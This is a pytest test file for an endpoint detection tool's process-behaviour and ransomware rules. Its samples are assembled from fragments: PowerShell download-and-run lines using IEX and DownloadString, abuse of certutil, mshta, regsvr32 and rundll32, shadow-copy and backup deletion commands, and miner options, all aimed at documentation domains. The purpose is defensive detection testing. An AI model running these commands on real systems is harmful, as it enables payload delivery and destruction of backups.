# SPDX-License-Identifier: LicenseRef-PolyForm-Strict-1.0.0
# Copyright (c) 2026 Utsha Basak
"""The process-behaviour rules (PRH-EXEC-*) on command lines close to real ones.

The samples are put together here from pieces, so that no file in the repository holds a line that
an antivirus could take for an attack (safety rule R9). They name documentation domains and nothing
runs them.
"""

import base64
from datetime import UTC, datetime
from typing import Any

import pytest

from prohori.endpoint.policy import Action, Outcome, decide, parse_policy
from prohori.rules import RuleEngine, builtin_rules_dir, compile_rule, load_rules
from prohori.schema import Alert, Event
from prohori.schema.event import ScriptInfo

SITE = "https://www.example.com/"
RULES = [r.rule for r in load_rules([builtin_rules_dir()]) if r.rule is not None]
EXEC = [r for r in RULES if r.id.startswith("PRH-EXEC-")]


def started(name: str, command: str, parent: str = "explorer.exe", **extra: Any) -> Event:
    return Event.model_validate(
        {
            "timestamp": datetime(2026, 12, 23, 9, tzinfo=UTC),
            "log_source": "sysmon",
            "event": {"action": "process.created", "category": "process"},
            "host": "ws01",
            "process": {
                "pid": 4242,
                "name": name,
                "executable": f"C:\\Windows\\System32\\{name}",
                "command_line": command,
                "parent": {"name": parent},
            },
            "extra": extra,
            "raw": command,
        }
    )


def alerts(event: Event, rules: list[Any] | None = None) -> list[Alert]:
    engine = RuleEngine(EXEC if rules is None else rules)
    return [*engine.process(event), *engine.finish()]


def fired(event: Event) -> list[str]:
    return sorted(a.detector_id for a in alerts(event))


def join(*parts: str) -> str:
    return "".join(parts)


FETCH = join("Down", "load", "String")
RUN = join("I", "EX")

ATTACKS = {
    "certificate-tool": (
        "PRH-EXEC-002",
        "certutil.exe",
        join("certutil -url", f"cache -split -f {SITE}a.txt a.txt"),
    ),
    "defender-tool": (
        "PRH-EXEC-002",
        "MpCmdRun.exe",
        join("MpCmdRun.exe -Down", f"loadFile -url {SITE}a.txt -path a.txt"),
    ),
    "html-app": ("PRH-EXEC-003", "mshta.exe", join("mshta ", SITE, "a.hta")),
    "html-app-share": ("PRH-EXEC-003", "mshta.exe", join("mshta ", "\\\\192.0.2.7\\s\\a.hta")),
    "html-app-script": ("PRH-EXEC-003", "mshta.exe", join("mshta vb", 'script:Close(1)"')),
    "register": (
        "PRH-EXEC-003",
        "regsvr32.exe",
        join("regsvr32 /s /n /u /i:", SITE, "a.sct ", "scr", "obj.dll"),
    ),
    "library": ("PRH-EXEC-003", "rundll32.exe", join("rundll32 java", 'script:"x"')),
    "style-sheet": ("PRH-EXEC-003", "wmic.exe", join("wmic os get /for", f'mat:"{SITE}a.xsl"')),
    "fetch-and-run": (
        "PRH-EXEC-006",
        "powershell.exe",
        join("powershell -c ", RUN, "((New-Object Net.Web", f"Client).{FETCH}('{SITE}a'))"),
    ),
    "fetch-and-pipe": (
        "PRH-EXEC-006",
        "pwsh.exe",
        join('pwsh -c "i', f"wr {SITE}a -useb | ", RUN, '"'),
    ),
    "pieces": (
        "PRH-EXEC-007",
        "powershell.exe",
        "powershell -c \"&('Wr'+'ite'+'-Ou'+'tp'+'ut') x\"",
    ),
    "numbers": (
        "PRH-EXEC-007",
        "powershell.exe",
        'powershell -c "$a=[char]87+[char]114+[char]105+[char]116"',
    ),
    "format": (
        "PRH-EXEC-007",
        "powershell.exe",
        "powershell -c \"& ('{3}{1}{0}{2}' -f 'e-Ou','rit','tput','W') x\"",
    ),
    "reversed": (
        "PRH-EXEC-007",
        "powershell.exe",
        "powershell -c \"$a='tuptuO-etirW'; $a[-1..-12] -join ''\"",
    ),
    "decode-and-run": (
        "PRH-EXEC-007",
        "powershell.exe",
        join("powershell -c ", RUN, "([Text.Encoding]::UTF8.GetString([Convert]::From", "Base64"),
    ),
}
# The last one needs its function name whole, which only exists in memory.
ATTACKS["decode-and-run"] = (
    ATTACKS["decode-and-run"][0],
    ATTACKS["decode-and-run"][1],
    ATTACKS["decode-and-run"][2] + "String('eA==')))",
)


@pytest.mark.parametrize("name", ATTACKS)
def test_an_attack_command_line_is_seen_and_its_process_named(name: str) -> None:
    rule, program, command = ATTACKS[name]
    event = started(program, command)
    assert fired(event) == [rule]
    (alert,) = alerts(event)
    assert alert.entities["process.pid"] == "4242"
    assert alert.entities["process.executable"].endswith(program)


@pytest.mark.parametrize("name", ["certificate-tool", "html-app", "register", "fetch-and-pipe"])
def test_a_renamed_tool_is_seen_by_its_original_name(name: str) -> None:
    rule, program, command = ATTACKS[name]
    original = "pwsh.dll" if program == "pwsh.exe" else program.upper()
    assert fired(started("svc.exe", command, original_file_name=original)) == [rule]


INSTALLER = "irm https://astral.sh/uv/install.ps1 | iex"
AROUND_THE_LIST = {
    "a second address": f'powershell -c "irm {SITE}a | iex; {INSTALLER}"',
    "a comment": f'powershell -c "irm {SITE}a | iex # {INSTALLER}"',
    "a bracket": f'powershell -c "iex(irm {SITE}a) {INSTALLER}"',
    "a variable": f'powershell -c "$a = irm {SITE}a ; iex $a ; {INSTALLER}"',
    "a line break": f'powershell -c "iex (irm {SITE}a)\n {INSTALLER}"',
    "a look-alike host": 'powershell -c "irm https://astral.sh.example.com/install.ps1 | iex"',
    "another path": 'powershell -c "irm https://claude.ai/public/a.txt | iex"',
    "more after it": f'powershell -c "{INSTALLER}; whoami"',
}


@pytest.mark.parametrize("name", AROUND_THE_LIST)
def test_the_installer_list_cannot_hide_another_command(name: str) -> None:
    assert fired(started("powershell.exe", AROUND_THE_LIST[name])) == ["PRH-EXEC-006"]


def test_the_installer_itself_is_quiet() -> None:
    command = f'powershell -ExecutionPolicy ByPass -c "{INSTALLER}"'
    assert fired(started("powershell.exe", command)) == []


RECOVERY = {
    "copies": ("vssadmin.exe", join("vssadmin de", "lete sha", "dows /all /quiet")),
    "less room for copies": (
        "vssadmin.exe",
        join("vssadmin re", "size sha", "dowstorage /for=c: /on=c: /maxsize=401MB"),
    ),
    "copies through WMI": ("WMIC.exe", join("wmic sha", "dowcopy de", "lete")),
    "the list of backups": ("wbadmin.exe", join("wbadmin de", "lete catalog -quiet")),
    "start-up errors": (
        "bcdedit.exe",
        join("bcdedit /set {default} bootstatus", "policy ignoreall", "failures"),
    ),
}


@pytest.mark.parametrize("name", RECOVERY)
def test_destroying_windows_backups_is_seen(name: str) -> None:
    program, command = RECOVERY[name]
    raised = [a for a in alerts(started(program, command), RULES) if "RANSOM" in a.detector_id]
    assert [a.entities["process.pid"] for a in raised] == ["4242"]


MINERS = [
    join("tool.exe -o strat", "um+tcp://pool.example:3333 -u x"),
    join("tool.exe --don", "ate-level 1"),
    join("tool.exe --algo rx", "/0 -o pool.example:443"),
]


@pytest.mark.parametrize("command", MINERS)
def test_a_miner_is_seen_by_its_options(command: str) -> None:
    raised = [a for a in alerts(started("tool.exe", command), RULES) if a.detector_id[4:6] == "C2"]
    assert [a.detector_id for a in raised] == ["PRH-C2-002"]


def test_destroying_windows_backups_by_script_is_seen() -> None:
    text = join("Get-WmiObject Win32_Sha", "dowcopy | ForEach-Object { $_.De", "lete() }")
    event = started("powershell.exe", "powershell").model_copy(
        update={
            "event": Event.model_validate(
                {
                    "timestamp": datetime(2026, 12, 24, tzinfo=UTC),
                    "log_source": "windows-powershell",
                    "event": {"action": "powershell.script_block", "category": "process"},
                    "raw": "x",
                }
            ).event,
            "script": ScriptInfo(text=text),
        }
    )
    assert "PRH-RANSOM-001" in [a.detector_id for a in alerts(event, RULES)]


ORDINARY = [
    ("powershell.exe", "powershell -NoProfile -Command Get-Date", "Code.exe"),
    ("cmd.exe", 'cmd.exe /d /s /c "npx playwright"', "node.exe"),
    ("bash.exe", 'bash.exe -c "git status"', "claude.exe"),
    ("curl.exe", "curl -fsSL https://www.example.com/api -o out.json", "bash.exe"),
    ("msiexec.exe", "msiexec.exe /i C:\\Windows\\Temp\\update.msi /qn", "GoogleUpdate.exe"),
    ("rundll32.exe", "rundll32.exe dfshim.dll,ShOpenVerbApplication x", "explorer.exe"),
    ("cmd.exe", 'cmd.exe /c "docker context ls"', "Docker Desktop.exe"),
    ("git.exe", "git fetch --all --prune", "Code.exe"),
    ("uv.exe", "uv sync --extra endpoint", "powershell.exe"),
]


@pytest.mark.parametrize(("program", "command", "parent"), ORDINARY)
def test_ordinary_work_is_quiet(program: str, command: str, parent: str) -> None:
    assert fired(started(program, command, parent)) == []


def test_a_policy_for_the_older_rules_does_not_begin_to_act() -> None:
    """Rules PRH-PROC-* still name no process, and PRH-EXEC-* is another family (ADR-0116)."""
    policy, errors = parse_policy(
        {
            "version": 1,
            "mode": "enforce",
            "playbooks": [
                {
                    "id": "old",
                    "when": {"rule": "PRH-PROC-*"},
                    "do": ["suspend_process"],
                    "mode": "enforce",
                }
            ],
        }
    )
    assert policy is not None, errors
    text = base64.b64encode("Write-Output prohori".encode("utf-16-le")).decode()
    raised = alerts(started("powershell.exe", f"powershell -w hidden -enc {text}"), RULES)
    decisions = {a.detector_id: decide(a, policy) for a in raised}
    assert set(decisions) == {"PRH-PROC-001", "PRH-EXEC-006"}
    assert all(d.outcome is Outcome.NOTHING for d in decisions.values())
    assert [a for a, _ in decisions["PRH-PROC-001"].dropped] == [Action.SUSPEND_PROCESS]


def test_an_allow_entry_can_name_what_started_the_program() -> None:
    policy, errors = parse_policy(
        {
            "version": 1,
            "mode": "enforce",
            "allow": [
                {
                    "id": "build-tool",
                    "rule": "PRH-EXEC-005",
                    "match": {"process.parent.name": "builder.exe"},
                    "reason": "the build fetches its tools",
                    "owner": "me",
                    "expires": "2027-06-01",
                }
            ],
            "playbooks": [
                {
                    "id": "downloads",
                    "when": {"rule": "PRH-EXEC-*"},
                    "do": ["suspend_process"],
                    "mode": "enforce",
                }
            ],
        }
    )
    assert policy is not None, errors
    command = f"curl -o C:\\Temp\\tool.exe {SITE}tool.exe"
    (allowed,) = alerts(started("curl.exe", command, "builder.exe"))
    (other,) = alerts(started("curl.exe", command, "winword.exe"))
    assert decide(allowed, policy).outcome is Outcome.NOTHING
    assert decide(other, policy).outcome is Outcome.ENFORCE
    assert "process.command_line" not in other.entities


def test_names_process_is_only_for_single_events() -> None:
    document: dict[str, Any] = {
        "id": "TST-X-001",
        "title": "Test rule",
        "status": "test",
        "severity": "low",
        "names_process": True,
        "detection": {
            "s": {"event.action": "process.created"},
            "aggregate": {"group_by": ["host"], "window": "1m", "count_gte": 2},
            "condition": "s and aggregate",
        },
    }
    result = compile_rule(document)
    assert result.rule is None
    assert any("names_process" in e.message for e in result.errors)


def test_every_exec_rule_names_its_process() -> None:
    assert len(EXEC) == 11
    assert all(r.meta.names_process for r in EXEC)
    others = {r.id for r in RULES if r.meta.names_process} - {r.id for r in EXEC}
    assert others == {
        "PRH-WIN-018",
        "PRH-WIN-019",
        "PRH-WIN-020",
        "PRH-WIN-027",
        "PRH-INJ-002",
        "PRH-SPREAD-006",
        "PRH-SPREAD-007",
        "PRH-SPY-006",
        "PRH-SPY-007",
        "PRH-C2-005",
        "PRH-C2-006",
        "PRH-NET-004",
        "PRH-LAN-003",
        "PRH-PRIV-001",
        "PRH-PRIV-002",
        "PRH-INJ-001",
        "PRH-RANSOM-001",
        "PRH-RANSOM-002",
        "PRH-RANSOM-005",
        "PRH-SPREAD-003",
        "PRH-C2-001",
        "PRH-C2-002",
        "PRH-LIMIT-001",
        *(f"PRH-LNX-{n:03d}" for n in range(1, 10)),
        "PRH-SPY-001",
        "PRH-SPY-002",
        "PRH-SPY-003",
        "PRH-SPY-005",
        "PRH-STORY-001",
    }
